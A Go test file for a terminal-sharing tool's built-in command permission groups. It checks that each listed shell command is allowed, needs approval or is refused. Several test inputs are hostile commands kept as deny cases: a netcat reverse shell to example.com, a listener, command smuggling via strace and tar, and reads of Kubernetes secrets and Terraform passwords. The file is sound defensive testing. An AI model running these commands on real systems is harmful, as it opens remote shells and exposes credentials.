// Package groups_test checks the built-in permission groups in this folder,
// loaded the way the binary loads them (embedded): one group per file, named
// after the file; no built-in default group redefined; every rule compiles;
// and the commands below are allowed, asked for or refused as intended.
package groups_test

import (
	"errors"
	"strings"
	"testing"

	"github.com/terminal-share/terminal-share/groups"
	"github.com/terminal-share/terminal-share/internal/config"
	"github.com/terminal-share/terminal-share/internal/policy"
)

func builtins(t *testing.T) *config.Config {
	t.Helper()
	cfg, err := config.LoadBuiltins()
	if err != nil {
		t.Fatal(err)
	}
	if err := cfg.Validate(); err != nil {
		t.Fatal(err)
	}
	return cfg
}

func TestOneGroupPerFile(t *testing.T) {
	defaults, err := config.LoadString(config.DefaultTOML)
	if err != nil {
		t.Fatal(err)
	}
	cfg := builtins(t)
	files := groups.Files()
	if len(files) == 0 {
		t.Fatal("no built-in group files embedded")
	}
	for _, f := range files {
		own, err := config.LoadString(f.TOML)
		if err != nil {
			t.Fatalf("%s: %v", f.Name, err)
		}
		want := strings.TrimSuffix(f.Name, ".toml")
		if len(own.Groups) != 1 {
			t.Errorf("%s defines %d groups, want one: %q", f.Name, len(own.Groups), want)
		}
		def, ok := own.Groups[want]
		if !ok {
			t.Errorf("%s must define [groups.%s]", f.Name, want)
			continue
		}
		if _, clash := defaults.Groups[want]; clash {
			t.Errorf("%s redefines the built-in default group %q", f.Name, want)
		}
		if src := cfg.GroupSources[want]; src != config.BuiltinSource+" groups/"+f.Name {
			t.Errorf("group %q comes from %q", want, src)
		}
		if strings.TrimSpace(def.Description) == "" {
			t.Errorf("group %q has no description", want)
		}
		r, err := cfg.Resolve([]string{want})
		if err != nil {
			t.Fatalf("group %q: %v", want, err)
		}
		if len(r.Allow)+len(r.AskAllow) == 0 {
			t.Errorf("group %q allows nothing", want)
		}
		for _, rules := range [][]string{r.Allow, r.AskAllow} {
			if _, err := policy.Compile(rules, r.Deny); err != nil {
				t.Errorf("group %q: %v", want, err)
			}
		}
	}
}

type verdict string

const (
	allow verdict = "allow" // runs (and is typed) without a question
	ask   verdict = "ask"   // allowed by an ask = true group: asks each time
	deny  verdict = "deny"  // a deny rule: refused, even with approval
	no    verdict = "no"    // not allowed: refused, or asked with --ask
)

func judge(t *testing.T, cfg *config.Config, groups []string, line string) verdict {
	t.Helper()
	r, err := cfg.Resolve(groups)
	if err != nil {
		t.Fatal(err)
	}
	pol, err := policy.Compile(r.Allow, r.Deny)
	if err != nil {
		t.Fatal(err)
	}
	askPol, err := policy.Compile(r.AskAllow, r.Deny)
	if err != nil {
		t.Fatal(err)
	}
	words, err := policy.Split(line)
	if err != nil {
		t.Fatalf("%q: %v", line, err)
	}
	argv := make([]string, len(words))
	for i, w := range words {
		argv[i] = w.Text
	}
	var denied *policy.DeniedError
	switch err := pol.Check(argv); {
	case err == nil:
		return allow
	case errors.As(err, &denied):
		return deny
	}
	if askPol.Check(argv) == nil {
		return ask
	}
	return no
}

func TestRules(t *testing.T) {
	cfg := builtins(t)

	cases := []struct {
		groups string
		line   string
		want   verdict
	}{
		// built-in base / shell-base
		{"base", "ls -la", allow},
		{"base", "grep -rn TODO .", allow},
		{"base", "sort -u names.txt", allow},
		{"base", "sort -o out.txt names.txt", deny},
		{"base", "sort -ro out.txt names.txt", deny},
		{"base", "sort --output=out.txt names.txt", deny},
		{"base", "sort --compress-program=sh x", deny},
		{"base", "tree -L 2", allow},
		{"base", "tree -o out.html", deny},
		{"base", "tree -aR", deny},
		{"base", "yq -i .a=1 x.yaml", deny},
		{"base", "yq .a x.yaml", allow},
		{"base", "rg --pre ./x foo", deny},
		{"base", "rg --pre=./x foo", deny},
		{"base", "rg -n foo", allow},
		{"base", "find . -name '*.go'", allow},
		{"base", "find . -name x -delete", deny},
		{"base", "date -Iseconds", allow},
		{"base", "date -s 2020-01-01", deny},
		{"base", "date 12081200", deny},
		{"base", "hostname -f", allow},
		{"base", "hostname evil", no},
		{"base", "file -C -m magic", deny},
		{"base", "curl https://example.com", no},
		{"base", "env", no},
		{"base", "awk 1 x", no},
		{"base", "uniq a b", no},
		{"shell-base", "ls", allow},
		{"shell-base", "curl -sSL https://example.com", allow},
		{"shell-base", "curl -I https://example.com", allow},
		{"shell-base", "curl -o x https://example.com", deny},
		{"shell-base", "curl -sSLo x https://example.com", deny},
		{"shell-base", "curl -O https://example.com/x", deny},
		{"shell-base", "curl --output x https://example.com", deny},
		{"shell-base", "curl -T x file:///tmp/y", deny},
		{"shell-base", "curl -K cfg https://example.com", deny},
		{"shell-base", "curl -c jar https://example.com", deny},
		{"shell-base", "wget https://example.com", no},

		// debug: files
		{"debug", "lsblk -f", allow},
		{"debug", "mount", allow},
		{"debug", "mount /dev/sdb1 /mnt", no},
		{"debug", "fuser -v /srv", allow},
		{"debug", "fuser -km /srv", deny},
		{"debug", "tar -tzf x.tar.gz", allow},
		{"debug", "tar tzf x.tar.gz", allow},
		{"debug", "tar -xzf x.tar.gz", deny},
		{"debug", "tar xzf x.tar.gz", deny},
		{"debug", "tar zxf x.tar.gz", deny},
		{"debug", "tar -tf x.tar -x", deny},
		{"debug", "tar -tf x.tar --to-command=sh", deny},
		{"debug", "tar -tf x.tar -I ./evil", deny},
		{"debug", "tar -tf host:x.tar", deny},
		{"debug", "unzip -l x.zip", allow},
		{"debug", "unzip x.zip", no},
		{"debug", "tune2fs -l /dev/sda1", allow},
		{"debug", "tune2fs -l -c 0 /dev/sda1", no},
		{"debug", "smartctl -a /dev/sda", allow},
		{"debug", "smartctl -a -t long /dev/sda", deny},

		// debug: perms
		{"debug", "namei -l /srv/app", allow},
		{"debug", "getfacl /srv", allow},
		{"debug", "getent passwd www-data", allow},
		{"debug", "getent shadow", no},
		{"debug", "lastlog -C -u x", deny},
		{"debug", "faillock --user bob", allow},
		{"debug", "faillock --user bob --reset", no},
		{"debug", "capsh --print", allow},
		{"debug", "capsh -- -c id", no},
		{"debug", "xattr -l f", allow},
		{"debug", "xattr -d com.apple.quarantine f", deny},
		{"debug", "codesign -dvvv /Applications/X.app", allow},
		{"debug", "codesign -s - x", deny},

		// debug: proc
		{"debug", "ps aux", allow},
		{"debug", "top -bn1", allow},
		{"debug", "top -b -n 1", allow},
		{"debug", "top", no},
		{"debug", "prlimit --pid 42", allow},
		{"debug", "prlimit --pid 42 --nofile=10", no},
		{"debug", "prlimit rm x", no},
		{"debug", "chrt -p 42", allow},
		{"debug", "chrt -p 10 42", no},
		{"debug", "sar -o out 1 1", deny},
		{"debug", "kill 42", no},

		// debug: net
		{"debug", "ping -c 3 example.com", allow},
		{"debug", "ping -f example.com", deny},
		{"debug", "ping -fc3 example.com", deny},
		{"debug", "ping -c3 -f example.com", deny},
		{"debug", "dig +short example.com", allow},
		{"debug", "ip a", allow},
		{"debug", "ip -br addr", allow},
		{"debug", "ip -4 -br addr", allow},
		{"debug", "ip route get 1.1.1.1", allow},
		{"debug", "ip addr show dev eth0", allow},
		{"debug", "ip -s link show eth0", allow},
		{"debug", "ip addr add 10.0.0.1/24 dev eth0", no},
		{"debug", "ip a a 10.0.0.1/24 dev eth0", no},
		{"debug", "ip link set eth0 down", no},
		{"debug", "ip link s eth0 down", no},
		{"debug", "ip route flush cache", no},
		{"debug", "ip -batch cmds", deny},
		{"debug", "ip -b cmds", deny},
		{"debug", "ip --force -batch cmds", deny},
		{"debug", "ip -f inet addr", no},
		{"debug", "ip netns exec x sh", deny},
		{"debug", "ip xfrm state", deny},
		{"debug", "ss -tlnp", allow},
		{"debug", "ss -K dst 1.2.3.4", deny},
		{"debug", "ss -tK dst 1.2.3.4", deny},
		{"debug", "ss -D out", deny},
		{"debug", "arp -n", allow},
		{"debug", "arp -d 10.0.0.1", deny},
		{"debug", "arp -n -d 10.0.0.1", deny},
		{"debug", "ethtool eth0", allow},
		{"debug", "ethtool -S eth0", allow},
		{"debug", "ethtool -s eth0 speed 10", no},
		{"debug", "ethtool -K eth0 tso off", no},
		{"debug", "nmcli connection show", allow},
		{"debug", "nmcli connection show --show-secrets wifi", deny},
		{"debug", "nmcli connection show -s wifi", deny},
		{"debug", "nmcli connection show -st wifi", deny},
		{"debug", "nmcli connection delete wifi", no},
		{"debug", "openssl s_client -connect example.com:443", allow},
		{"debug", "openssl x509 -in c.pem -noout -text", allow},
		{"debug", "openssl x509 -in c.pem -out d.pem", deny},
		{"debug", "openssl s_client -engine ./x.so -connect a:443", deny},
		{"debug", "nc -zv example.com 443", allow},
		{"debug", "nc -l 4444", deny},
		{"debug", "nc -lvp 4444", deny},
		{"debug", "nc -e /bin/sh example.com 4444", deny},
		{"debug", "nc -U /var/run/docker.sock", deny},
		{"debug", "nft list ruleset", allow},
		{"debug", "nft list ruleset ';' flush ruleset", deny},
		{"debug", "nft flush ruleset", no},
		{"debug", "iptables -nvL", allow},
		{"debug", "iptables -t nat -L", allow},
		{"debug", "iptables -L -Z", deny},
		{"debug", "iptables -F", deny},
		{"debug", "iptables -L --modprobe=/x", deny},
		{"debug", "firewall-cmd --list-all", allow},
		{"debug", "firewall-cmd --list-all --add-port=80/tcp", deny},
		{"debug", "ufw status", allow},
		{"debug", "ufw disable", no},
		{"debug", "resolvectl status", allow},
		{"debug", "resolvectl dns eth0", allow},
		{"debug", "resolvectl dns eth0 1.1.1.1", no},
		{"debug", "pfctl -sr", allow},
		{"debug", "pfctl -sr -F all", deny},

		// logs
		{"debug", "journalctl -u nginx --since today --no-pager", allow},
		{"debug", "journalctl --vacuum-size=1M", deny},
		{"debug", "journalctl --rotate", deny},
		{"debug", "dmesg -T", allow},
		{"debug", "dmesg -C", deny},
		{"debug", "dmesg -Tc", deny},
		{"debug", "coredumpctl list", allow},
		{"debug", "coredumpctl debug", no},
		{"debug", "log show --last 5m", allow},
		{"debug", "log erase --all", no},

		// services
		{"debug", "systemctl status nginx", allow},
		{"debug", "systemctl --user status pipewire", allow},
		{"debug", "systemctl --no-pager -l status nginx", allow},
		{"debug", "systemctl list-units --failed", allow},
		{"debug", "systemctl is-active nginx", allow},
		{"debug", "systemctl restart nginx", no},
		{"debug", "systemctl restart nginx status", no},
		{"debug", "systemctl --user restart pipewire", no},
		{"debug", "systemctl -H root@db status nginx", deny},
		{"debug", "service nginx status", allow},
		{"debug", "service nginx stop", no},

		// sysinfo
		{"debug", "lscpu", allow},
		{"debug", "sysctl net.ipv4.ip_forward", allow},
		{"debug", "sysctl -w net.ipv4.ip_forward=1", deny},
		{"debug", "sysctl net.ipv4.ip_forward=1", deny},
		{"debug", "sysctl -p /etc/sysctl.conf", deny},
		{"debug", "timedatectl status", allow},
		{"debug", "timedatectl set-time 2020-01-01", no},
		{"debug", "hostnamectl set-hostname x", no},
		{"debug", "nvidia-smi -q", allow},
		{"debug", "nvidia-smi -q -f out.txt", deny},
		{"debug", "nvidia-smi --query-gpu=name --format=csv", allow},
		{"debug", "nvidia-smi -pl 100", deny},
		{"debug", "chronyc tracking", allow},
		{"debug", "chronyc makestep", no},

		// packages
		{"debug", "rpm -qa", allow},
		{"debug", "rpm -qf /usr/bin/ls", allow},
		{"debug", "rpm -q --eval '%(id)'", deny},
		{"debug", "rpm -qa --qf '%{NAME}'", deny},
		{"debug", "rpm -i x.rpm", no},
		{"debug", "dnf list --installed", allow},
		{"debug", "dnf install x", no},
		{"debug", "dnf list --setopt=pluginpath=/tmp", deny},
		{"debug", "dpkg -l", allow},
		{"debug", "dpkg -i x.deb", no},
		{"debug", "apt list --installed", allow},
		{"debug", "apt install x", no},
		{"debug", "apt list -o APT::x=y", deny},
		{"debug", "pacman -Qi bash", allow},
		{"debug", "pacman -Siy bash", deny},
		{"debug", "pacman -Syu", deny},
		{"debug", "brew list", allow},
		{"debug", "brew install x", no},
		{"debug", "pip list", allow},
		{"debug", "pip install x", no},

		// debug bundles everything read-only, with shell-base
		{"debug", "ls", allow},
		{"debug", "curl -sI https://example.com", allow},
		{"debug", "ss -tlnp", allow},
		{"debug", "journalctl -b", allow},
		{"debug", "kill 1", no},
		{"debug", "systemctl restart nginx", no},

		// admin: ask groups
		{"admin", "kill -TERM 42", ask},
		{"admin", "pkill -f worker", ask},
		{"admin", "systemctl restart nginx", ask},
		{"admin", "systemctl --user restart pipewire", ask},
		{"admin", "systemctl status nginx", allow}, // admin includes debug
		{"admin", "ls -la", allow},
		{"admin", "ss -tlnp", allow},
		{"admin", "systemctl status nginx", allow},
		{"admin", "systemctl restart nginx", ask},
		{"admin", "systemctl -H root@db restart nginx", deny},
		{"admin", "systemctl daemon-reload", ask},
		{"admin", "strace -f -p 42", ask},
		{"admin", "strace -o '|sh' -p 42", deny},
		{"admin", "strace -p 42 -o out", deny},
		{"admin", "gdb -p 42 -batch -ex bt", ask},
		{"admin", "perf record -o x -p 42", deny},
		{"admin", "tcpdump -ni eth0 port 53", ask},
		{"admin", "tcpdump -w x.pcap -z ./evil", deny},
		{"admin", "tshark -X lua_script:x.lua", deny},

		// containers
		{"containers", "docker ps -a", allow},
		{"containers", "docker compose logs -f web", allow},
		{"containers", "docker compose up -d", allow},
		{"containers", "docker run --rm alpine", no},
		{"containers", "docker exec -it web sh", no},
		{"containers", "docker -H tcp://x:2375 ps", deny},
		{"containers", "docker compose run --privileged web", deny},
		{"containers", "podman ps", allow},
		{"containers", "podman pod ps", allow},
		{"containers", "podman --remote ps", deny},
		{"containers", "podman -r ps", deny},
		{"containers", "nerdctl ps -a", allow},
		{"containers", "nerdctl compose up -d", allow},
		{"containers", "nerdctl --address /x.sock ps", deny},
		{"containers", "crictl ps", allow},
		{"containers", "crictl logs abc", allow},
		{"containers", "crictl stop abc", no},
		{"containers", "crictl rm abc", no},
		{"containers", "crictl -r unix:///x.sock ps", deny},
		{"containers", "ctr -n k8s.io containers ls", allow},
		{"containers", "ctr images ls", allow},
		{"containers", "ctr tasks kill x", no},
		{"containers", "ctr -a /x.sock images ls", deny},

		// kubernetes
		{"kubernetes", "kubectl get pods -n web", allow},
		{"kubernetes", "kubectl logs deploy/web --tail 50", allow},
		{"kubernetes", "kubectl get secrets", deny},
		{"kubernetes", "kubectl get secret/db -o yaml", deny},
		{"kubernetes", "kubectl get pods,secrets", deny},
		{"kubernetes", "kubectl get --raw /api/v1/namespaces/x/secrets", deny},
		{"kubernetes", "kubectl config view --raw", deny},
		{"kubernetes", "kubectl get pods --as system:admin", deny},
		{"kubernetes", "kubectl delete pod web-1", ask},
		{"kubernetes", "kubectl exec -it web-1 -- sh", ask},
		{"kubernetes", "kubectl get pods,secrets", deny},
		{"kubernetes", "kubectl get pods", allow},
		{"kubernetes", "kubectl rollout restart deploy/web", ask},
		{"kubernetes", "kubectl delete pod web-1", ask},
		{"kubernetes", "kubectl create secret generic x", deny},
		{"kubernetes", "helm list -A", allow},
		{"kubernetes", "helm get manifest web", allow},
		{"kubernetes", "helm get values web", no},
		{"kubernetes", "helm template . --post-renderer ./x", deny},
		{"kubernetes", "helm upgrade web .", no},

		// terraform
		{"terraform", "terraform plan", allow},
		{"terraform", "terraform apply", no},
		{"terraform", "terraform destroy", no},
		{"terraform", "terraform init -migrate-state", deny},
		{"terraform", "terraform init --migrate-state=true", deny},
		{"terraform", "terraform output -json", deny},
		{"terraform", "terraform output --raw db_password", deny},
		{"terraform", "terraform output", allow},
		{"terraform", "tofu plan", allow},
		{"terraform", "terraform state rm x", no},

		// toolchains and lint
		{"toolchains", "cargo test", allow},
		{"toolchains", "go test ./...", allow},
		{"toolchains", "npm test", allow},
		{"toolchains", "pytest -q", allow},
		{"toolchains", "terraform apply", no},
		{"toolchains", "cargo install x", no},
		{"toolchains", "cargo publish", no},
		{"toolchains", "./gradlew test", allow},
		{"toolchains", "gradlew test", no},
		{"toolchains", "cmake --build build", allow},
		{"toolchains", "dotnet test", allow},
		{"toolchains", "dotnet nuget push x", no},
		{"lint", "shellcheck x.sh", allow},
		{"lint", "actionlint -shellcheck=./evil", deny},
		{"lint", "actionlint --pyflakes=./evil", deny},
		{"lint", "ruff check .", allow},
		{"lint", "ruff format .", no},
	}
	for _, c := range cases {
		groups := strings.Split(c.groups, ",")
		if got := judge(t, cfg, groups, c.line); got != c.want {
			t.Errorf("[%s] %s: got %s, want %s", c.groups, c.line, got, c.want)
		}
	}
}
